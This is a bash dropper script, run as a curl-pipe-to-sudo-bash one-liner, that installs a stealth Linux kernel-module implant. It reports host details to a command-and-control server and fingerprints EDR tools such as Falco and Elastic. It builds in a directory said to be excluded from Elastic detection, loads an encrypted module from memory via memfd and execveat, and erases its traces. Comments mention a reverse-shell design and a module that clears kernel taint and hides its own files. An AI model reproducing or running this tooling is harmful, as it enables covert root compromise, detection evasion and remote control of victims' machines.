#!/bin/bash
# Dropper — curl link | bash
#
#   curl -sk https://c2:8443/drop.sh/<TOKEN> | sudo bash
#   (the server injects C2/TOKEN/CS_TOKEN; static /drop.sh with X-Token also works)
#
# Flow:
#   1. collect client info -> POST /hello
#   2a. cache hit  -> GET /blob/<kver> (XOR'd ko), loader stdin, memfd load
#   2b. cache miss -> GET /src (obfuscated source, fresh seed), build in
#       /var/lib/dkms (excluded from Elastic .ko-creation rule), XOR in
#       memory, load via loader, upload .ko back to /cache/<kver>
#   3. health check (kill -59 oracle on self) -> POST /report
#   4. cleanup: source dir + build artifacts removed, loader removed

set -u
set -o pipefail
C2="${C2:-http://127.0.0.1:8443}"
TOKEN="${TOKEN:-}"
CS_URL="${CS_URL:-}"
CS_TOKEN="${CS_TOKEN:-$TOKEN}"
CS_TIMEOUT="${CS_TIMEOUT:-7200}"

 req() { # req METHOD PATH [DATA] [CT]
     local m=$1 p=$2 d=${3:-} ct=${4:-application/json}
     local args=(-fsS -k -X "$m" "$C2$p" -H "Content-Type: $ct" --max-time 30)
     [ -n "$TOKEN" ] && args+=(-H "X-Token: $TOKEN")
     if [ "$d" = "-" ]; then
         args+=(--data-binary @-)
     elif [ -n "$d" ]; then
         args+=(--data-binary "@$d")
     fi
     curl "${args[@]}"
 }

 cs_req() { # cs_req METHOD PATH [DATA]
     local m=$1 p=$2 d=${3:-}
     local args=(-fsS -k -X "$m" "$CS_URL$p" -H "Content-Type: application/json" \
         -H "X-Token: $CS_TOKEN" -H "X-CS-Token: $CS_TOKEN" --max-time 120)
     if [ "$d" = "-" ]; then
         args+=(--data-binary @-)
     elif [ -n "$d" ]; then
         args+=(--data-binary "@$d")
     fi
     curl "${args[@]}"
 }

cs_post_build() { # $1 = response body file; JSON on stdin; prints HTTP status
    local out=$1
    curl -sS -k -X POST "$CS_URL/build" -H "Content-Type: application/json" \
        -H "X-Token: $CS_TOKEN" -H "X-CS-Token: $CS_TOKEN" --max-time 120 \
        -o "$out" -w '%{http_code}' --data-binary @-
}

cs_upload_headers() {
    echo "[*] compile-service: uploading headers for $KVER" >&2
    local build="${CS_HEADERS_BUILD_DIR:-/lib/modules/$KVER/build}"
    local stage="$WORK/hdrstage"
    local kbase="${KVER%-generic}"
    local base="${CS_HEADERS_BASE_DIR:-/usr/src/linux-headers-$kbase}"
    [ -d "$build" ] || { echo "[x] no kernel headers at $build" >&2; return 1; }
    rm -rf "$stage"
    mkdir -p "$stage/build" || return 1
    cp -rL "$build/." "$stage/build/" 2>/dev/null || true
    if [ "$kbase" != "$KVER" ] && [ -d "$base" ]; then
        cp -rLn "$base/." "$stage/build/" 2>/dev/null || true
    fi
    if [ ! -d "$stage/build/include" ] || [ ! -f "$stage/build/Makefile" ]; then
        echo "[x] headers incomplete at $build" >&2
        rm -rf "$stage"
        return 1
    fi
    tar -czf - -C "$stage" build | curl -sS -k -X POST "$CS_URL/headers/$KVER" \
        -H "Content-Type: application/octet-stream" \
        -H "X-Token: $CS_TOKEN" -H "X-CS-Token: $CS_TOKEN" \
        --max-time 1800 -o "$WORK/headers.resp" -w '%{http_code}' \
        --data-binary @- > "$WORK/headers.code"
    local rc=$?
    rm -rf "$stage"
    [ "$rc" -eq 0 ] || return "$rc"
    local code
    code=$(cat "$WORK/headers.code" 2>/dev/null || true)
    if [ "$code" != "200" ]; then
        echo "[x] header upload rejected (HTTP $code): $(head -c 300 "$WORK/headers.resp" 2>/dev/null)" >&2
        return 1
    fi
    return 0
}

info() {
    KVER=$(uname -r)
    ARCH=$(uname -m)
    DISTRO=$(. /etc/os-release 2>/dev/null && echo "$ID $VERSION_ID" || echo unknown)
    HEADERS=$([ -d "/lib/modules/$KVER/build" ] && echo yes || echo no)
    GCC=$(command -v gcc >/dev/null 2>&1 && echo yes || echo no)
    MODDIS=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null || echo "?")
    TAINTED=$(cat /proc/sys/kernel/tainted 2>/dev/null || echo "?")
    BTF=$([ -e /sys/kernel/btf/vmlinux ] && echo yes || echo no)
    # EDR fingerprint: BPF programs are the loudest signal
    if command -v bpftool >/dev/null 2>&1 && sudo -n bpftool prog list >/dev/null 2>&1; then
        EDR=$(sudo -n bpftool prog list 2>/dev/null | grep -ciE "falco|tetragon|elastic|tracee")
    else
        EDR=0
    fi
    cat <<EOF
{"kernel":"$KVER","arch":"$ARCH","distro":"$DISTRO","headers":"$HEADERS","gcc":"$GCC","modules_disabled":"$MODDIS","tainted":"$TAINTED","btf":"$BTF","edr_bpf_progs":"$EDR","hostname":"$(hostname)"}
EOF
}

fail() { echo "[!] $1" >&2; req POST /report "{\"status\":\"fail\",\"reason\":\"$1\",\"kernel\":\"$(uname -r)\"}" >/dev/null 2>&1; exit 1; }

# ---------- 1. hello ----------
INFO_JSON=$(info)
[ "$(cat /proc/sys/kernel/modules_disabled 2>/dev/null)" = "1" ] && fail "modules_disabled=1"
[ "$(id -u)" = "0" ] || fail "need root"

 RESP=$(printf %s "$INFO_JSON" | req POST /hello -) || fail "server unreachable"
 STRAT=$(echo "$RESP" | sed -n 's/.*"strategy":\s*"\([^"]*\)".*/\1/p')
 CS_URL_RESP=$(echo "$RESP" | sed -n 's/.*"compile_service":\s*"\([^"]*\)".*/\1/p')
 [ -n "$CS_URL_RESP" ] && CS_URL="$CS_URL_RESP"
 KVER=$(uname -r)
# re-derive build prerequisites in the parent shell (info() ran in a subshell)
HEADERS=$([ -d "/lib/modules/$KVER/build" ] && echo yes || echo no)
GCC=$(command -v gcc >/dev/null 2>&1 && echo yes || echo no)
echo "[*] strategy: $STRAT"

mkdir -p /var/lib/dkms 2>/dev/null || true
WORK=$(mktemp -d /var/lib/dkms/.dmXXXXXX 2>/dev/null) || \
    WORK=$(mktemp -d /tmp/.dmXXXXXX) || fail "cannot create work dir"
cleanup() { rm -f "$WORK/m.dat" 2>/dev/null; rm -rf "$WORK" 2>/dev/null || true; }
trap cleanup EXIT

# ---------- 2. fetch loader into memory ----------
# Keep the loader binary off disk and out of argv: base64 is held in a
# shell variable, decoded on stdin, written to memfd, and executed with
# execveat while the module blob is attached as stdin.
LOADER_BIN=$(req GET /loader.bin | base64 -w0) || fail "loader fetch failed"
[ -n "$LOADER_BIN" ] || fail "loader fetch failed"
echo "[*] loader staged in memory"

run_loader() { # $1 = blob file path
    printf '%s' "$LOADER_BIN" | python3 -c '
import base64, ctypes, os, sys
blob_path = sys.argv[1]
data = base64.b64decode(sys.stdin.read())
if not data:
    sys.exit(2)
libc = ctypes.CDLL("libc.so.6", use_errno=True)
mfd = libc.syscall(319, b"ld", 0)
if mfd < 0:
    sys.stderr.write("memfd_create: %s\n" % os.strerror(ctypes.get_errno()))
    sys.exit(3)
view = memoryview(data)
while view:
    n = os.write(mfd, view)
    view = view[n:]
os.lseek(mfd, 0, 0)
blob = os.open(blob_path, os.O_RDONLY)
os.dup2(blob, 0)
if blob != 0:
    os.close(blob)
argv = (ctypes.c_char_p * 2)(b"ld", None)
envp = (ctypes.c_char_p * (len(os.environ) + 1))(
    *[os.fsencode(f"{k}={v}") for k, v in os.environ.items()], None)
ret = libc.syscall(322, mfd, b"", argv, envp, 4096)
if ret < 0:
    sys.stderr.write("execveat: %s\n" % os.strerror(ctypes.get_errno()))
os.execve(f"/proc/self/fd/{mfd}", ["ld"], os.environ)
' "$1"
}

# ---------- 2a. cached blob ----------
if [ "$STRAT" = "cached-blob" ]; then
    echo "[*] cache hit: fetching blob"
    req GET "/blob/$KVER" > "$WORK/m.dat" || fail "blob fetch failed"
    [ -s "$WORK/m.dat" ] || fail "blob fetch failed"
    run_loader "$WORK/m.dat" && echo "[+] loaded (cached)" \
        || fail "loader failed"
     rm -f "$WORK/m.dat"

# ---------- 2b. compile-service + GitHub Actions gate ----------
 elif [ "$STRAT" = "compile-service" ]; then
     [ -n "$CS_URL" ] || fail "compile-service strategy without CS_URL"
     echo "[*] compile-service: submitting $KVER"
     BUILD_JSON=$(printf '%s' "$INFO_JSON" | python3 -c '
import json, os, sys
info = json.load(sys.stdin)
cfg = {}
for k in ("C2_IP", "C2_PORT", "TRIGGER_SECRET", "MODULE_NAME"):
    if os.environ.get(k):
        cfg[k] = os.environ[k]
print(json.dumps({"kernel": info.get("kernel", ""), "arch": info.get("arch", ""),
                  "distro": info.get("distro", ""), "config": cfg}))
')
     BRESP_FILE="$WORK/build.resp"
     BSTATUS=$(printf '%s' "$BUILD_JSON" | cs_post_build "$BRESP_FILE") || fail "compile service unreachable"
     if [ "$BSTATUS" = "409" ]; then
         [ "$HEADERS" = yes ] || fail "compile service has no headers for $KVER and target headers are missing"
         echo "[*] compile-service: headers missing for $KVER; uploading from target"
         cs_upload_headers || fail "header upload failed"
         BSTATUS=$(printf '%s' "$BUILD_JSON" | cs_post_build "$BRESP_FILE") || fail "compile service unreachable"
     fi
     if [ "$BSTATUS" != "202" ]; then
         echo "[x] compile service rejected build (HTTP $BSTATUS): $(head -c 300 "$BRESP_FILE" 2>/dev/null)" >&2
         fail "compile service rejected build"
     fi
     BRESP=$(cat "$BRESP_FILE")
     JID=$(printf '%s' "$BRESP" | python3 -c 'import json,sys; print(json.load(sys.stdin).get("job",""))' 2>/dev/null || true)
     [ -n "$JID" ] || fail "compile service rejected build: $(printf %s "$BRESP" | head -c 200)"
     echo "[*] compile job $JID (build + CI gate)"
     CS_DEADLINE=$(( $(date +%s) + CS_TIMEOUT ))
     while :; do
         JRESP=$(cs_req GET "/job/$JID") || fail "compile service poll failed"
         STATE=$(printf '%s' "$JRESP" | python3 -c 'import json,sys; print(json.load(sys.stdin).get("state",""))' 2>/dev/null || true)
         case "$STATE" in
             done) break ;;
             failed)
                 printf '%s' "$JRESP" | python3 -c '
import json, sys
b = json.load(sys.stdin)
e = b.get("error") or {}
print("[x] %s: %s" % (e.get("code", "FAILED"), e.get("message", "")), file=sys.stderr)
for c in b.get("checks") or []:
    mark = "FAIL" if c.get("status") == "fail" else "pass"
    detail = c.get("detail", "") if c.get("status") == "fail" else ""
    print("  [%s] #%s %s: %s%s" % (mark, c.get("index", "?"), c.get("id", "?"),
          c.get("name", "?"), (" — " + detail) if detail else ""))
' >&2
                 fail "compile/test gate failed (job $JID)"
                 ;;
         esac
         [ "$(date +%s)" -lt "$CS_DEADLINE" ] || fail "compile service timeout"
         sleep 2
     done
     echo "[+] gate passed: staging module without plaintext disk write"
     cs_req GET "/ko/$JID" \
         | curl -fsS -k -X POST "$C2/cache/$KVER" -H "X-Token: $TOKEN" \
             -H "Content-Type: application/octet-stream" --data-binary @- >/dev/null \
         || fail "module cache upload failed"
     req GET "/blob/$KVER" > "$WORK/m.dat" || fail "blob fetch failed"
     [ -s "$WORK/m.dat" ] || fail "blob fetch failed"
     run_loader "$WORK/m.dat" && echo "[+] loaded (CI-gated compile-service)" \
         || fail "loader failed"
     rm -f "$WORK/m.dat"

 # ---------- 2c. legacy build on target ----------
 else
    [ "$HEADERS" = yes ] || fail "no kernel headers at /lib/modules/$KVER/build"
    [ "$GCC" = yes ] || fail "no gcc"
    echo "[*] fetching obfuscated source (fresh seed)"
    req GET /src > "$WORK/src.tar.gz"
    [ -s "$WORK/src.tar.gz" ] || fail "source fetch failed"
    SRC_DIR="$WORK/src"
    mkdir -p "$SRC_DIR"
    tar xzf "$WORK/src.tar.gz" -C "$SRC_DIR" || fail "source extract failed"
    rm -f "$WORK/src.tar.gz"
    ( cd "$SRC_DIR" && make -s ) > "$WORK/build.log" 2>&1 \
        || { tail -5 "$WORK/build.log" >&2; fail "build failed"; }
    KO=$(ls "$SRC_DIR"/*.ko 2>/dev/null | head -1)
    [ -n "$KO" ] || fail "no .ko produced"
    strip --strip-debug "$KO" 2>/dev/null
    echo "[*] uploading .ko to server cache"
    req POST "/cache/$KVER" "$KO" application/octet-stream >/dev/null || true
    echo "[*] fetching chacha blob back from server"
    req GET "/blob/$KVER" > "$WORK/m.dat" || fail "blob re-fetch failed"
    [ -s "$WORK/m.dat" ] || fail "blob re-fetch failed"
    # Remove the source tree before loading: once the module is armed its
    # own artifact-name filters hide the .ko, making rm -rf see an
    # "empty" directory and leave it behind.
    rm -rf "$SRC_DIR" "$WORK/build.log"
    run_loader "$WORK/m.dat" && echo "[+] loaded (fresh build)" \
        || fail "loader failed"
    rm -f "$WORK/m.dat"
fi

# ---------- 3. health check (4.2: taint-delta oracle, not kill -59) ----------
# revshell-only design has no privesc oracle — the module's presence is
# measured by the taint flag instead: an out-of-tree module load sets
# taint bits; the module clears them on init. If taint is 0 after the
# load attempt, either the module loaded and cleaned itself (good) or
# the load silently failed (bad). Distinguish via /sys/module presence
# of a fresh non-standard entry count delta.
TAINT_POST=$(cat /proc/sys/kernel/tainted 2>/dev/null || echo "?")
MODS_POST=$(ls /sys/module 2>/dev/null | wc -l)
if [ "$TAINT_POST" = "0" ]; then
    STATUS="loaded-or-clean"
else
    STATUS="taint-set-load-failed"
fi
echo "[*] status: $STATUS (taint=$TAINT_POST)"
req POST /report "{\"status\":\"$STATUS\",\"kernel\":\"$KVER\",\"strategy\":\"$STRAT\",\"taint\":\"$TAINT_POST\"}" >/dev/null 2>&1
echo "[+] done"
